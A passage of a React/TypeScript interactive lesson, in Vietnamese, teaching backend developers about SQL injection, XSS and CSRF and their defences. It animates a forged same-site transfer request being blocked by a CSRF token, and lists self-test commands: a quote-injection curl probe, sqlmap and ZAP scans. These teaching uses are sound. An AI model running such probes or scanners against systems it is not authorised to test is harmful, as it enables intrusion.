        log: log.warn('POST từ promo.bank.vn: same-site → có Cookie: sid'),
      },
      (s) => {
        s.active = ['victim', 'bank'];
        s.st.evil = { text: 'giờ là promo.bank.vn', tone: 'danger' };
        s.st.bank = { text: 'có sid, session hợp lệ', tone: 'kernel' };
        s.st.victim = { text: 'POST same-site, kèm cookie', tone: 'danger' };
        s.layers[0].st = 'miss';
        s.pkt = { key: 'post2', at: 1.5, layers: ['HTTP POST /transfer', { text: 'Cookie: sid', tone: 'danger' }], caption: 'Origin: promo.bank.vn' };
        s.left = panel('Request trình duyệt gửi đi', 'danger', [
          'POST /transfer HTTP/1.1',
          'Host: bank.vn',
          row('Origin: ', g('https://promo.bank.vn', 'danger')),
          'Sec-Fetch-Site: same-site',
          row('Cookie: ', g('sid=7a1e93c0…', 'danger', true)),
          '',
          row('to=hacker-acc&amount=50000000', g('  (không có _csrf)', 'danger')),
        ]);
      },
    );

    r.step(
      {
        title: 'Lớp 2: CSRF token không khớp → 403',
        note: (
          <>
            <p>
              Server so trường <code>_csrf</code> trong form với token <code>csrf</code> lưu trong session. Token là 32 byte ngẫu nhiên chỉ nằm trong trang
              form thật của bank.vn. Trang của kẻ tấn công không đọc được trang đó (same-origin policy chặn đọc response cross-origin),
              nên không thể điền đúng token. Kết quả: <b>403</b>.
            </p>
            <p className="muted">
              Form thật của bank.vn có token đúng nên vẫn chạy bình thường. Thực tế dùng so sánh hằng thời gian (
              Go <code>subtle.ConstantTimeCompare</code>, Node <code>crypto.timingSafeEqual</code>) và thư viện có sẵn của framework.
            </p>
          </>
        ),
        code: 'routes:@csrfCheck',
        log: log.ok('403 CSRF token sai'),
      },
      (s) => {
        s.active = ['bank', 'victim'];
        s.st.bank = { text: '403: token sai', tone: 'ok' };
        s.pkt = { key: 'resp2', at: 1.5, layers: ['HTTP 403', { text: 'CSRF token sai', tone: 'ok' }], caption: 'không chuyển tiền' };
        s.layers[1].st = 'hit';
        s.right = panel('Kiểm tra ở server bank.vn', 'ok', [
          row(g('session.csrf  = ', 'muted'), g('c3b9f0…e71a', 'dns', true)),
          row(g('req.body._csrf = ', 'muted'), g('undefined', 'danger', true)),
          '',
          row(g('khác nhau → 403, số dư giữ nguyên', 'ok')),
          'nạn nhân   80.000.000 ₫',
        ]);
        s.verdict = { text: 'tấn công BỊ CHẶN', tone: 'ok' };
      },
    );
  }

  r.step(
    {
      title: 'Tổng kết: cookie tự đi theo, nên cần bằng chứng ý định',
      note: (
        <p>
          CSRF lợi dụng việc trình duyệt tự gửi cookie tới domain đích. Chặn bằng SameSite=Lax/Strict (không gửi cookie cho request
          cross-site nguy hiểm), CSRF token (bằng chứng request xuất phát từ trang của bạn), kiểm Origin / Sec-Fetch-Site, và không bao
          giờ đổi dữ liệu bằng GET. Thử {def ? 'tắt' : 'bật'} "Bật phòng thủ" để so sánh.
        </p>
      ),
      log: def ? log.ok('CSRF: SameSite + token') : log.warn('CSRF: mất 50 triệu'),
    },
    (s) => {
      s.pkt = null;
      s.active = [];
    },
  );
}

/* ---------------- Hiển thị ---------------- */

const BOX_Y = 24;
const BOX_H = 96;
const PKT_Y = 156;

function layout(n: number) {
  const w = n === 4 ? 200 : 220;
  const gap = (960 - 40 - n * w) / (n - 1);
  return Array.from({ length: n }, (_, i) => 20 + i * (w + gap)).map((x) => ({ x, w, cx: x + w / 2 }));
}

function segStyle(sg: Seg): CSSProperties {
  const st: CSSProperties = {};
  if (sg.tone) st.color = sg.tone === 'muted' ? 'var(--muted)' : `var(--c-${sg.tone})`;
  if (sg.hl) {
    st.background = `color-mix(in srgb, var(--c-${sg.tone ?? 'muted'}) 18%, transparent)`;
    st.borderRadius = 3;
    st.padding = '0 2px';
  }
  return st;
}

function PanelView({ p }: { p: Panel | null }): ReactNode {
  if (!p) return null;
  return (
    <div className={`minitable tone-${p.tone}`} style={{ height: '100%', boxSizing: 'border-box' }}>
      <div className="minitable-title">{p.title}</div>
      <div style={{ padding: '6px 9px', fontFamily: 'var(--mono)', fontSize: 12, lineHeight: 1.5 }}>
        {p.rows.map((r, i) => (
          <div key={i} style={{ whiteSpace: 'pre-wrap', overflowWrap: 'anywhere', minHeight: 9 }}>
            {r.map((sg, j) => (
              <span key={j} style={segStyle(sg)}>
                {sg.t}
              </span>
            ))}
          </div>
        ))}
      </div>
    </div>
  );
}

const LAYER_LOOK: Record<LayerSt, { tone: Tone; mark: string; solid?: boolean }> = {
  off: { tone: 'muted', mark: '○' },
  on: { tone: 'app', mark: '●' },
  hit: { tone: 'ok', mark: '✓', solid: true },
  miss: { tone: 'danger', mark: '✗' },
};

function View({ frame, inputs }: ViewProps<S>) {
  const s = frame.state;
  const attack = (['sqli', 'xss', 'csrf'].includes(String(inputs.attack)) ? String(inputs.attack) : 'sqli') as Attack;
  const actors = ACTORS[attack];
  const pos = layout(actors.length);
  const pktX = (at: number) => {
    const i = Math.max(0, Math.min(actors.length - 1, Math.floor(at)));
    const j = Math.min(actors.length - 1, i + 1);
    return pos[i].cx + (at - i) * (pos[j].cx - pos[i].cx);
  };
  let lx = 128;
  return (
    <Stage label="Tấn công web và cách chặn">
      {actors.slice(1).map((a, i) => (
        <Wire key={a.id} from={[pos[i].x + pos[i].w, BOX_Y + BOX_H / 2]} to={[pos[i + 1].x, BOX_Y + BOX_H / 2]} tone="muted" dashed />
      ))}
      {actors.map((a, i) => {
        const st = s.st[a.id];
        return (
          <Box key={a.id} x={pos[i].x} y={BOX_Y} w={pos[i].w} h={BOX_H} title={a.title} sub={a.sub} tone={a.tone} active={s.active.includes(a.id)}>
            {st && (
              <text x={12} y={74} className="box-sub" style={{ fill: st.tone === 'muted' ? 'var(--muted)' : `var(--c-${st.tone})` }}>
                {st.text}
              </text>
            )}
          </Box>
        );
      })}
      {s.pkt && <Packet key={s.pkt.key} x={pktX(s.pkt.at)} y={PKT_Y} layers={s.pkt.layers} caption={s.pkt.caption} />}

      <Html x={20} y={204} w={455} h={268}>
        <PanelView p={s.left} />
      </Html>
      <Html x={485} y={204} w={455} h={268}>
        <PanelView p={s.right} />
      </Html>

      <Label x={20} y={503} size={14} weight={600}>
        Lớp phòng thủ:
      </Label>
      {s.layers.map((l) => {
        const look = LAYER_LOOK[l.st];
        const text = `${look.mark} ${l.name}`;
        const x = lx;
        lx += text.length * 6.7 + 26;
        return <Pill key={l.name} x={x} y={489} text={text} tone={look.tone} solid={look.solid} />;
      })}
      <Pill x={845} y={489} anchor="middle" text={s.verdict.text} tone={s.verdict.tone} solid={s.verdict.tone !== 'muted'} />
    </Stage>
  );
}

/* ---------------- Giải thích ---------------- */

function Explain() {
  return (
    <>
      <h2>Vì sao backend developer phải hiểu tấn công web?</h2>
      <p>
        Ba lỗ hổng trong bài này đã có mặt trong OWASP Top 10 suốt hơn 15 năm, và chúng hiếm khi do "hacker siêu đẳng". Chúng đến từ những
        dòng code rất bình thường: nối chuỗi SQL cho nhanh, dán dữ liệu vào HTML, tin rằng có cookie là người dùng thật sự muốn làm việc
        đó. Hiểu cơ chế thì bạn nhận ra lỗi ngay khi review code, thay vì chờ bị khai thác.
      </p>

      <h2>Một ý tưởng chung: dữ liệu bị hiểu thành lệnh</h2>
      <p>
        SQL injection và XSS là cùng một bệnh: chuỗi người dùng gửi lên được ghép vào một ngôn ngữ khác (SQL, HTML/JS) mà không có ranh
        giới rõ ràng, nên trình thông dịch của ngôn ngữ đó (parser Postgres, trình duyệt) coi một phần dữ liệu là cú pháp. Cách chữa cũng
        chung: <b>giữ ranh giới</b> giữa code và dữ liệu, tốt nhất là bằng cơ chế của chính hệ thống chứ không phải tự escape tay.
      </p>
      <p>
        CSRF thì khác: không có gì bị "hiểu nhầm". Trình duyệt làm đúng luật, tự gửi cookie tới domain đích. Vấn đề là server coi "có cookie
        hợp lệ" là "người dùng muốn làm việc này".
      </p>

      <h2>SQL injection</h2>
      <ul>
        <li>
          <b>Nối chuỗi</b>: driver gửi một message <code>Query</code> chứa toàn bộ text. Parser không biết đâu là phần bạn viết.
        </li>
        <li>
          <b>Parameterized query</b>: driver gửi <code>Parse</code> (SQL với <code>$1, $2</code>) rồi <code>Bind</code> (giá trị). Cấu trúc
          câu đã chốt trước khi giá trị tới, nên giá trị không thể đổi cấu trúc. Đây là câu trả lời ngắn gọn cho "vì sao parameterized
          query chặn được SQL injection".
        </li>
        <li>
          <b>Không tham số hoá được</b> tên bảng, tên cột, chiều <code>ASC/DESC</code>. Với những chỗ đó dùng whitelist:{' '}
          <code>{"const col = { name: 'name', date: 'created_at' }[req.query.sort] ?? 'id'"}</code>.
        </li>
        <li>
          ORM không tự động an toàn: <code>prisma.$queryRawUnsafe</code>, <code>sequelize.query(`... ${'${x}'}`)</code>,{' '}
          <code>knex.raw("..." + x)</code> vẫn là nối chuỗi. Dùng bản có tham số: <code>knex.raw("... = ?", [x])</code>, tagged template{' '}
          <code>prisma.$queryRaw`... ${'${x}'}`</code>.
        </li>
      </ul>

      <h2>XSS: ba kiểu</h2>
      <table>
        <thead>
          <tr>
            <th>Kiểu</th>
            <th>Payload nằm ở đâu</th>
            <th>Ví dụ</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td>Stored</td>
            <td>DB của bạn, hiện cho mọi người xem</td>
            <td>bình luận, tên hiển thị, tên file upload</td>
          </tr>
          <tr>
            <td>Reflected</td>
            <td>URL, server phản chiếu lại trong response</td>
            <td>
              <code>/search?q=&lt;script&gt;</code> → "Không tìm thấy &lt;script&gt;…"
            </td>
          </tr>
          <tr>
            <td>DOM-based</td>
            <td>Chỉ ở client, JS tự đưa dữ liệu vào DOM</td>
            <td>
              <code>el.innerHTML = location.hash</code>
            </td>
          </tr>
        </tbody>
      </table>
      <p>
        Escape phải đúng <b>ngữ cảnh</b>: trong nội dung HTML, trong thuộc tính (luôn đặt trong nháy kép), trong URL (
        <code>encodeURIComponent</code>, và chặn <code>javascript:</code>), trong JS (<code>JSON.stringify</code> rồi escape{' '}
        <code>&lt;/</code>). Cần cho phép HTML (editor rich text) thì dùng sanitizer whitelist như DOMPurify, đừng tự viết regex.
      </p>

      <h2>CSRF và cookie SameSite</h2>
      <table>
        <thead>
          <tr>
            <th>SameSite</th>
            <th>Cookie gửi kèm request cross-site?</th>
            <th>Dùng khi</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td>Strict</td>
            <td>Không bao giờ (kể cả bấm link từ site khác)</td>
            <td>Ngân hàng, trang admin</td>
          </tr>
          <tr>
            <td>Lax</td>
            <td>Chỉ điều hướng GET cấp cao nhất (bấm link)</td>
            <td>Mặc định hợp lý cho cookie phiên</td>
          </tr>
          <tr>
            <td>None (bắt buộc Secure)</td>
            <td>Luôn luôn</td>
            <td>Widget nhúng iframe, SSO cần cookie cross-site; khi đó bắt buộc có CSRF token</td>
          </tr>
        </tbody>
      </table>
      <ul>
        <li>
          Lax vẫn gửi cookie cho GET điều hướng, nên <b>đừng bao giờ đổi trạng thái bằng GET</b> (<code>GET /delete?id=5</code>). Xem bài{' '}
          <a href="#/lesson/rest-api-design">Thiết kế REST API</a> về method an toàn.
        </li>
        <li>
          "Site" là tên miền gốc (eTLD+1): <code>promo.bank.vn</code> và <code>bank.vn</code> cùng site. Subdomain bị chiếm là đường vòng
          qua SameSite.
        </li>
        <li>
          API dùng header <code>Authorization: Bearer</code> (không dùng cookie) thì không bị CSRF kiểu này, vì trình duyệt không tự gửi
          header đó. Nhưng token lưu ở <code>localStorage</code> lại bị XSS đọc được: không có lựa chọn miễn phí. Xem{' '}
          <a href="#/lesson/auth-session-jwt">Session vs JWT</a>.
        </li>
        <li>
          Lớp phụ rẻ: kiểm <code>Origin</code> hoặc <code>Sec-Fetch-Site</code> cho mọi request thay đổi dữ liệu, từ chối nếu không phải
          site của bạn.
        </li>
      </ul>

      <h2>Hiểu nhầm hay gặp</h2>
      <ul>
        <li>
          "Đã validate input ở frontend": kẻ tấn công dùng <code>curl</code>, không dùng form của bạn.
        </li>
        <li>"HTTPS chống được mấy cái này": TLS chỉ bảo vệ đường truyền; payload vẫn tới server nguyên vẹn, có mã hoá hẳn hoi.</li>
        <li>"CORS chặn CSRF": CORS chỉ quyết định script có được đọc response không. Form POST "đơn giản" vẫn được gửi đi.</li>
        <li>"Escape khi lưu vào DB": dữ liệu bị bẩn cho mọi nơi khác dùng nó, và vẫn sai khi xuất ra ngữ cảnh khác HTML.</li>
        <li>"HttpOnly là chống được XSS": nó chỉ chống trộm cookie; script độc vẫn gọi API thay người dùng được.</li>
      </ul>

      <h2>Tự kiểm tra trên hệ thống của bạn</h2>
      <pre>
        <code>{`# Xem câu SQL thật Postgres nhận (dev): Parse/Bind hiện thành "execute <unnamed>: ... $1"
ALTER SYSTEM SET log_statement = 'all'; SELECT pg_reload_conf();
tail -f /var/log/postgresql/postgresql-16-main.log

# Thử một dấu nháy đơn: nếu API trả 500 "syntax error" là có vấn đề
curl -s "http://localhost:3000/orders?q='"

# Xem cờ cookie và CSP server trả về
curl -sI https://your-app.example/login | grep -i -E 'set-cookie|content-security-policy'

# Express: helmet đặt sẵn CSP và các header bảo mật khác
npm i helmet   # app.use(helmet())

# Quét tự động (chỉ trên hệ thống của bạn!)
sqlmap -u "http://localhost:3000/orders?q=A100" --batch
docker run -t zaproxy/zap-stable zap-baseline.py -t http://host.docker.internal:3000`}</code>
      </pre>
      <p>
        Liên quan: <a href="#/lesson/http-basics">HTTP cơ bản</a> (header, cookie), <a href="#/lesson/tls-handshake">HTTPS &amp; TLS</a>,{' '}
        <a href="#/lesson/auth-session-jwt">Session vs JWT</a>, <a href="#/lesson/rate-limiting">Rate limiting</a> (làm chậm dò mật khẩu
        và quét tự động).
      </p>
    </>
  );
}

const lesson: Lesson<S> = {
  id: 'web-security',
  section: 'api',
  order: 704,
  level: 'Junior',
  title: 'Bảo mật web: SQL injection, XSS, CSRF',
  short: 'Bảo mật web',
  summary: 'Xem từng kiểu tấn công đi vào hệ thống ra sao và cách chặn: parameterized query, escape output, SameSite cookie, CSRF token.',
  code: [
    { name: 'routes', lang: 'go', source: '', variants: ROUTES, caption: 'Server: bản lỗi ❌ và bản an toàn ✅' },
    { name: 'attacker.txt', lang: 'text', source: ATTACKER_TXT, caption: 'Payload kẻ tấn công dùng' },
    { name: 'postgres-wire.txt', lang: 'text', source: WIRE_TXT, caption: 'Postgres nhận gì trên dây' },
  ],
  inputs: [
    {
      key: 'attack',
      label: 'Kiểu tấn công',
      type: 'select',
      options: [
        { value: 'sqli', label: 'SQL injection' },
        { value: 'xss', label: 'Stored XSS (trộm cookie)' },
        { value: 'csrf', label: 'CSRF (form tự submit)' },
      ],
    },
    { key: 'defense', label: 'Bật phòng thủ', type: 'toggle', hint: 'Parameterized query / escape + CSP + HttpOnly / SameSite + CSRF token' },
  ],
  defaults: { attack: 'sqli', defense: false },
  build,
  View,
  Explain,
  legend: [
    { tone: 'app', label: 'Server / dữ liệu người dùng' },
    { tone: 'kernel', label: 'Database' },
    { tone: 'net', label: 'Trình duyệt nạn nhân / cookie' },
    { tone: 'dns', label: 'Tham số $1, CSRF token' },
    { tone: 'danger', label: 'Kẻ tấn công / dữ liệu thành code' },
    { tone: 'ok', label: 'Lớp phòng thủ đã chặn' },
  ],
};

export default lesson;
